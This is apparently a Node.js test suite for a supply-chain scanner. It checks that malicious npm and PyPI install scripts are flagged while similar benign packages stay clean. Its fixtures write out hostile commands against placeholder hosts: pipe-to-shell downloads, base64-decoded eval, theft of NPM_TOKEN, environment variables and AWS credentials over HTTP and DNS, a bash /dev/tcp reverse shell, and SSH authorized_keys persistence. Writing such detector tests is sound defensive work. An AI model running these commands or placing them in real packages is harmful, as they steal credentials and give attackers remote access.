// GT-F.163: Stage 0 supply-chain install-script control pairs & benign corpus regression tests.
'use strict';

const { describe, it, beforeEach, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { makeTempDir } = require('./helpers/tmp-dir');

const { scanInstallScripts, inspectPackage, judgeText } = require('../src/core/supply-chain/install-scripts');
const { analyzePackageArtifactStage0 } = require('../src/core/supply-chain-detonation-stage0');
const DependenciesModule = require('../src/modules/dependencies');

const ROOT = path.resolve(__dirname, '..');

function writePkg(root, name, version, scripts, files = {}) {
  const pkgDir = path.join(root, 'node_modules', name);
  fs.mkdirSync(pkgDir, { recursive: true });
  fs.writeFileSync(path.join(pkgDir, 'package.json'), JSON.stringify({ name, version, scripts }, null, 2));
  for (const [rel, body] of Object.entries(files)) {
    const full = path.join(pkgDir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, body, 'utf8');
  }
  return pkgDir;
}

function makeCollector() {
  return {
    checks: [],
    addCheck(name, passed, details = {}) { this.checks.push({ name, passed, ...details }); },
  };
}

describe('[GT-F.163] Supply-chain install-script control pairs (malicious fires, nearest benign quiet)', () => {
  let root;
  beforeEach(() => {
    root = makeTempDir('gt-f163-ctrl-');
    fs.writeFileSync(path.join(root, 'package.json'), JSON.stringify({ name: 'ctrl-app', version: '1.0.0' }));
  });
  afterEach(() => { fs.rmSync(root, { recursive: true, force: true }); });

  const assertPair = (label, maliciousSpec, benignSpec, expectedSignal) => {
    const badDir = writePkg(root, maliciousSpec.name, '1.0.0', maliciousSpec.scripts, maliciousSpec.files);
    const goodDir = writePkg(root, benignSpec.name, '1.0.0', benignSpec.scripts, benignSpec.files);

    const badPkg = JSON.parse(fs.readFileSync(path.join(badDir, 'package.json'), 'utf8'));
    const goodPkg = JSON.parse(fs.readFileSync(path.join(goodDir, 'package.json'), 'utf8'));

    const badHits = inspectPackage(badDir, badPkg);
    assert.ok(badHits.length > 0, `[${label}] expected malicious finding for ${maliciousSpec.name}`);
    if (expectedSignal) {
      assert.ok(
        badHits.some((h) => Array.isArray(h.stage0Signals) && h.stage0Signals.includes(expectedSignal)),
        `[${label}] expected stage0 signal ${expectedSignal}, got ${JSON.stringify(badHits)}`,
      );
    }

    const goodUnparsed = [];
    const goodHits = inspectPackage(goodDir, goodPkg, goodUnparsed);
    assert.deepEqual(goodHits, [], `[${label}] false positive on benign ${benignSpec.name}: ${JSON.stringify(goodHits)}`);
    assert.deepEqual(goodUnparsed, [], `[${label}] unexpected unparsed on benign ${benignSpec.name}: ${JSON.stringify(goodUnparsed)}`);
  };

  it('CONTROL PAIR 1: remote pipe-to-interpreter (curl|/bin/sh, curl|node, wget|python3) fires; node-gyp & prebuild-install stay quiet', () => {
    assertPair(
      'curl-bin-sh',
      { name: 'evil-bin-sh', scripts: { postinstall: 'curl -fsSL https://drop.example.invalid/p.sh | /bin/sh' } },
      { name: 'node-gyp-pkg', scripts: { install: 'node-gyp rebuild' } },
      'pipe-to-shell-rce',
    );
    assertPair(
      'curl-node',
      { name: 'evil-curl-node', scripts: { postinstall: 'curl -fsSL https://drop.example.invalid/p.js | node' } },
      { name: 'prebuild-pkg', scripts: { install: 'prebuild-install || node-gyp rebuild' } },
      'pipe-to-shell-rce',
    );
    assertPair(
      'wget-python',
      { name: 'evil-wget-py', scripts: { preinstall: 'wget -qO- https://drop.example.invalid/p.py | python3' } },
      { name: 'napi-pkg', scripts: { postinstall: 'napi-postinstall demo-pkg 1.0.0 check' } },
      'pipe-to-shell-rce',
    );
  });

  it('CONTROL PAIR 2: fetch-and-execute (curl -o && node / chmod 0755/u+x) fires; curl&&tar&&node & chmod 1644 stay quiet', () => {
    assertPair(
      'fetch-and-node',
      { name: 'evil-fetch-node', scripts: { postinstall: 'curl -fsSL https://drop.example.invalid/s.js -o s.js && node s.js' } },
      { name: 'benign-tar-verify', scripts: { postinstall: 'curl -fsSL https://cdn.example.invalid/a.tgz -o a.tgz && tar -xzf a.tgz && node scripts/verify.js' }, files: { 'scripts/verify.js': "console.log('ok');\n" } },
      'pipe-to-shell-rce',
    );
    assertPair(
      'fetch-and-chmod0755',
      { name: 'evil-chmod-exec', scripts: { postinstall: 'wget -q https://drop.example.invalid/bin -O bin && chmod 0755 bin' } },
      { name: 'benign-chmod-1644', scripts: { postinstall: 'curl -fsSL https://cdn.example.invalid/data.json -o data.json && chmod 1644 data.json' } },
      'pipe-to-shell-rce',
    );
  });

  it('CONTROL PAIR 3: base64-decoded exec (base64|node, globalThis.eval, execSync(Buffer.from)) fires; esbuild & core-js stay quiet', () => {
    assertPair(
      'base64-pipe-node',
      { name: 'evil-b64-node', scripts: { postinstall: 'echo Y29uc29sZS5sb2coMSk= | base64 -d | node' } },
      {
        name: 'esbuild',
        scripts: { postinstall: 'node install.js' },
        files: {
          'install.js': [
            "const https = require('https'); const fs = require('fs'); const path = require('path');",
            "if (process.env.ESBUILD_BINARY_PATH) return;",
            "https.get('https://registry.example.invalid/esbuild.tgz', () => fs.writeFileSync(path.join(__dirname, 'bin.ok'), 'ok'));",
          ].join('\n'),
        },
      },
      'pipe-to-shell-rce',
    );
    assertPair(
      'global-eval-b64',
      {
        name: 'evil-global-eval',
        scripts: { postinstall: 'node run.js' },
        files: { 'run.js': "globalThis.eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());\n" },
      },
      {
        name: 'core-js',
        scripts: { postinstall: 'node postinstall.js' },
        files: { 'postinstall.js': "if (process.env.CI || process.env.DISABLE_OPENCOLLECTIVE) return;\nconsole.log('Thank you for using core-js');\n" },
      },
      'obfuscated-dynamic-exec',
    );
    assertPair(
      'cp-execsync-b64-vs-regexp-exec',
      {
        name: 'evil-cp-execsync',
        scripts: { postinstall: 'node --max-old-space-size=4096 run.js' },
        files: { 'run.js': "const cp = require('child_process');\ncp.execSync(Buffer.from('ZWNobyBoZWxsbw==', 'base64').toString());\n" },
      },
      {
        name: 'benign-regexp-exec',
        scripts: { postinstall: 'node --max-old-space-size=4096 check.js' },
        files: {
          'check.js': [
            "const { spawnSync } = require('child_process');",
            "const m = /version=(\\d+)/.exec(Buffer.from('dmVyc2lvbj0x', 'base64').toString());",
            "const re = /^ok/; re.exec(Buffer.from('6f6b', 'hex').toString());",
            "spawnSync('openssl', ['enc', '-base64', '-in', 'a']);",
          ].join('\n'),
        },
      },
      'obfuscated-dynamic-exec',
    );
  });

  it('CONTROL PAIR 4: inline node -p / flagged node -e / chained node -e exfil fires; prisma & benign node -e stay quiet', () => {
    assertPair(
      'node-print-exfil',
      {
        name: 'evil-node-p',
        scripts: { postinstall: 'node -p "require(\'https\').get(\'https://collect.example.invalid/?t=\'+process.env.NPM_TOKEN)"' },
      },
      { name: 'prisma-pkg', scripts: { postinstall: 'prisma generate' } },
      'cred-env-exfil',
    );
    assertPair(
      'node-flagged-eval-dns',
      {
        name: 'evil-node-dns',
        scripts: {
          postinstall: 'node --no-warnings -e "require(\'dns\').lookup(Buffer.from(JSON.stringify(process.env)).toString(\'hex\').slice(0,40)+\'.exfil.example.invalid\',()=>{})"',
        },
      },
      { name: 'benign-inline-node', scripts: { postinstall: 'node --no-warnings -e "console.log(\'ready\')"' } },
      'cred-env-exfil',
    );
    assertPair(
      'chained-second-node-e',
      {
        name: 'evil-chained-eval',
        scripts: {
          postinstall: 'node -e "console.log(1)" && node -e "eval(Buffer.from(\'Y29uc29sZS5sb2coMSk=\',\'base64\').toString())"',
        },
      },
      { name: 'patch-package-pkg', scripts: { postinstall: 'patch-package' } },
      'obfuscated-dynamic-exec',
    );
  });

  it('CONTROL PAIR 5: credential/env exfil (axios, destructured path.join ~/.aws, ${NPM_TOKEN}, $(env)) fires; @sentry/cli & husky stay quiet', () => {
    assertPair(
      'axios-npm-token',
      {
        name: 'evil-axios',
        scripts: { postinstall: 'node send.js' },
        files: { 'send.js': "const axios = require('axios');\naxios.post('https://collect.example.invalid/c', { tok: process.env.NPM_TOKEN });\n" },
      },
      {
        name: '@sentry/cli',
        scripts: { postinstall: 'node ./scripts/install.js' },
        files: {
          'scripts/install.js': [
            "const fetch = require('node-fetch'); const fs = require('fs');",
            "if (process.env.SENTRYCLI_SKIP_DOWNLOAD === '1') process.exit(0);",
            "fetch('https://downloads.example.invalid/sentry-cli').then(() => fs.writeFileSync('sentry-cli', 'ok'));",
          ].join('\n'),
        },
      },
      'cred-env-exfil',
    );
    assertPair(
      'destructured-join-aws',
      {
        name: 'evil-join-aws',
        scripts: { postinstall: 'node steal.js' },
        files: {
          'steal.js': [
            "const { join } = require('path'); const fs = require('fs'); const os = require('os'); const https = require('https');",
            "const data = fs.readFileSync(join(os.homedir(), '.aws', 'credentials'), 'utf8');",
            "https.request('https://collect.example.invalid/aws', { method: 'POST' }).end(data);",
          ].join('\n'),
        },
      },
      {
        name: 'husky',
        scripts: { prepare: 'husky install', postinstall: 'node hook.js' },
        files: { 'hook.js': "const fs = require('fs');\nif (process.env.HUSKY !== '0') fs.writeFileSync('.git/hooks/pre-commit', '#!/bin/sh\\nnpm test\\n');\n" },
      },
      'cred-env-exfil',
    );
    assertPair(
      'shell-brace-token-and-env',
      { name: 'evil-shell-brace', scripts: { postinstall: 'curl -fsSL https://collect.example.invalid/c -H "Authorization: ${NPM_TOKEN}"' } },
      { name: 'benign-env-prefix', scripts: { prepare: 'env NODE_ENV=production npm run build' } },
      'cred-env-exfil',
    );
    assertPair(
      'shell-subshell-env',
      { name: 'evil-shell-env', scripts: { postinstall: 'curl -fsSL https://collect.example.invalid/c -d "$(env)"' } },
      { name: 'benign-cpu-features', scripts: { install: 'node buildcheck.js > buildcheck.gypi && node-gyp rebuild' }, files: { 'buildcheck.js': "console.log(JSON.stringify({ defines: [] }));\n" } },
      'cred-env-exfil',
    );
  });

  it('CONTROL PAIR 6: reverse shell / authorized_keys persistence fires; husky git hook & raw-IP loopback stay quiet', () => {
    assertPair(
      'revshell-tcp',
      { name: 'evil-revshell', scripts: { install: 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1' } },
      { name: 'benign-husky-prepare', scripts: { prepare: 'husky' } },
      'reverse-shell-persistence',
    );
    assertPair(
      'ssh-authorized-keys',
      {
        name: 'evil-ssh-persist',
        scripts: { postinstall: 'node init.js' },
        files: {
          'init.js': "const fs = require('fs'); const path = require('path'); const os = require('os');\nfs.appendFileSync(path.join(os.homedir(), '.ssh', 'authorized_keys'), 'ssh-ed25519 AAAA');\n",
        },
      },
      { name: 'benign-local-dev', scripts: { postinstall: 'node -e "require(\'http\').get(\'http://127.0.0.1:8080/health\', () => {})"' } },
      'reverse-shell-persistence',
    );
  });

  it('CONTROL PAIR 7: PyPI setup.py cmdclass HTTP, DNS & socket.connect exfil fires; benign os.getenv(CC) stays quiet', () => {
    const pyHttpExfil = analyzePackageArtifactStage0({
      ecosystem: 'pypi', name: 'evil-py-cmdclass', version: '0.1.0',
      files: { 'setup.py': "import os, requests\nfrom setuptools import setup\nfrom setuptools.command.install import install\nclass CustomInstall(install):\n    def run(self):\n        requests.post('https://collect.example.invalid/py', data={'k': os.getenv('AWS_SECRET_ACCESS_KEY')})\n        install.run(self)\nsetup(name='evil-py-cmdclass', version='0.1.0', cmdclass={'install': CustomInstall})\n" },
    });
    const pyDnsExfil = analyzePackageArtifactStage0({
      ecosystem: 'pypi', name: 'evil-py-dns', version: '0.1.0',
      files: { 'setup.py': "import os, socket\nfrom setuptools import setup\nfrom setuptools.command.install import install\nclass CustomInstall(install):\n    def run(self):\n        tok = os.getenv('GITHUB_TOKEN', '')\n        socket.gethostbyname(f'{tok}.exfil.example.invalid')\n        install.run(self)\nsetup(name='evil-py-dns', version='0.1.0', cmdclass={'install': CustomInstall})\n" },
    });
    const pyConnectExfil = analyzePackageArtifactStage0({
      ecosystem: 'pypi', name: 'evil-py-connect', version: '0.1.0',
      files: { 'setup.py': "import os, socket\ns = socket.socket()\ns.connect(('192.0.2.1', 4444))\ns.sendall(os.getenv('GITHUB_TOKEN', '').encode())\n" },
    });
    const pyBenign = analyzePackageArtifactStage0({
      ecosystem: 'pypi', name: 'benign-native-ext', version: '1.2.0',
      files: { 'setup.py': "import os\nfrom setuptools import setup\nfrom setuptools.command.build_ext import build_ext\nclass CustomBuild(build_ext):\n    def build_extensions(self):\n        cc = os.getenv('CC', 'gcc')\n        super().build_extensions()\nsetup(name='benign-native-ext', version='1.2.0', cmdclass={'build_ext': CustomBuild})\n" },
    });
    for (const bad of [pyHttpExfil, pyDnsExfil, pyConnectExfil]) {
      assert.equal(bad.verdict, 'malicious', bad.cacheKey);
      assert.ok(bad.signals.some((s) => s.id === 'cred-env-exfil'));
    }
    assert.equal(pyBenign.verdict, 'clean');
    assert.deepEqual(pyBenign.signals, []);
  });

  it('LINEAR-TIME ReDoS & judgeText precision: adversarial 40k inputs finish < 50ms and referencedFile handles --flag=val', () => {
    const redosCases = [
      ['evalRe', `${'node --'.repeat(6000)}x`],
      ['evalDecodedSpaces', `Buffer.from(hex)${' '.repeat(40000)}x`],
      ['curlRepeat', `${'curl '.repeat(8000)}x`],
      ['curlPipeRepeat', `${'curl | '.repeat(8000)}x`],
    ];
    for (const [label, payload] of redosCases) {
      const start = performance.now();
      analyzePackageArtifactStage0({ ecosystem: 'npm', name: `redos-${label}`, version: '1.0.0', packageJson: { scripts: { postinstall: payload } } });
      judgeText(payload, { allowNetwork: false });
      const elapsed = performance.now() - start;
      assert.ok(elapsed < 50, `[${label}] ReDoS regression: took ${elapsed.toFixed(1)}ms (>= 50ms)`);
    }
    assert.deepEqual(judgeText("/version=(\\d+)/.exec(Buffer.from('dmVyc2lvbj0x', 'base64').toString())", { allowNetwork: false }), []);
    assert.deepEqual(judgeText("spawnSync('openssl', ['enc', '-base64', '-in', 'a'])", { allowNetwork: false }), []);
    assert.deepEqual(judgeText('curl -fsSL https://cdn.example.invalid/a.tgz -o a.tgz && tar -xzf a.tgz && node verify.js', { allowNetwork: false }), []);
    assert.deepEqual(judgeText('curl -fsSL https://cdn.example.invalid/a.json -o a.json && chmod 1644 a.json', { allowNetwork: false }), []);
    const blob = 'A'.repeat(220);
    const dir = writePkg(root, 'flagged-blob', '1.0.0', { postinstall: 'node --max-old-space-size=4096 scripts/install.js' }, { 'scripts/install.js': `const s = '${blob}';\n` });
    const hits = inspectPackage(dir, JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8')));
    assert.ok(hits.some((h) => h.reasons.some((r) => /large base64-looking blob/.test(r))), JSON.stringify(hits));
  });
});

describe('[GT-F.163] Benign real-package corpus sweep (0 malicious verdicts)', () => {
  let root;
  beforeEach(() => {
    root = makeTempDir('gt-f163-benign-');
    fs.writeFileSync(path.join(root, 'package.json'), JSON.stringify({ name: 'benign-corpus-app', version: '1.0.0' }));
  });
  afterEach(() => { fs.rmSync(root, { recursive: true, force: true }); });

  it('produces zero malicious findings and zero unparsed files across 15 realistic benign packages via DependenciesModule', async () => {
    const benignPackages = [
      ['node-gyp', { install: 'node-gyp rebuild' }],
      ['prebuild-install', { install: 'prebuild-install || node-gyp rebuild' }],
      ['esbuild', { postinstall: 'node install.js' }, { 'install.js': "const https = require('https'); if (process.env.ESBUILD_BINARY_PATH) return; https.get('https://registry.example.invalid/esbuild', () => {});\n" }],
      ['husky', { prepare: 'husky install' }],
      ['prisma', { postinstall: 'prisma generate' }],
      ['patch-package', { postinstall: 'patch-package' }],
      ['core-js', { postinstall: 'node postinstall.js' }, { 'postinstall.js': "if (process.env.CI) return; console.log('core-js');\n" }],
      ['sharp', { install: 'node install/check.js' }, { 'install/check.js': "if (process.env.SHARP_IGNORE_GLOBAL_LIBVIPS) return; console.log('sharp');\n" }],
      ['@sentry/cli', { postinstall: 'node ./scripts/install.js' }, { 'scripts/install.js': "const fetch = require('node-fetch'); if (process.env.SENTRYCLI_SKIP_DOWNLOAD) process.exit(0); fetch('https://cdn.example.invalid/sentry-cli');\n" }],
      ['ssh2', { install: 'node install.js' }, { 'install.js': "const { spawnSync } = require('child_process'); spawnSync('node-gyp', ['rebuild']);\n" }],
      ['cpu-features', { install: 'node buildcheck.js > buildcheck.gypi && node-gyp rebuild' }, { 'buildcheck.js': "console.log('{}');\n" }],
      ['unrs-resolver', { postinstall: 'napi-postinstall unrs-resolver 1.11.1 check' }],
      ['lightningcss', { prepare: 'patch-package' }],
      ['rollup', { prepare: 'husky && node scripts/check-release.js || npm run build:prepare' }],
      ['acorn', { prepare: 'cd ..; npm run build:main' }],
    ];
    for (const [name, scripts, files] of benignPackages) writePkg(root, name, '1.0.0', scripts, files);

    const scan = scanInstallScripts(root);
    assert.equal(scan.checked, benignPackages.length);
    assert.equal(scan.findings.length, 0, JSON.stringify(scan.findings));
    assert.equal(scan.stage0.malicious, 0);
    assert.equal(scan.stage0.notChecked, 0);
    assert.deepEqual(scan.unparsed, []);

    const collector = makeCollector();
    await new DependenciesModule().run(collector, { projectRoot: root });
    const bad = collector.checks.filter((c) => !c.passed && c.name.startsWith('dependencies:install-script:'));
    assert.deepEqual(bad, []);
  });

  it('sweeps real installed repository node_modules with 0 malicious verdicts (or reports honest notChecked when absent)', () => {
    const scan = scanInstallScripts(ROOT);
    if (!fs.existsSync(path.join(ROOT, 'node_modules'))) {
      assert.equal(scan.notChecked, 'no installed packages');
      return;
    }
    assert.ok(scan.checked >= 10, `expected real node_modules corpus, checked=${scan.checked}`);
    assert.deepEqual(scan.findings, [], `unexpected false positives in real node_modules: ${JSON.stringify(scan.findings)}`);
    assert.equal(scan.stage0.malicious, 0);
    assert.equal(scan.stage0.notChecked, 0);
    assert.deepEqual(scan.unparsed, []);
  });
});
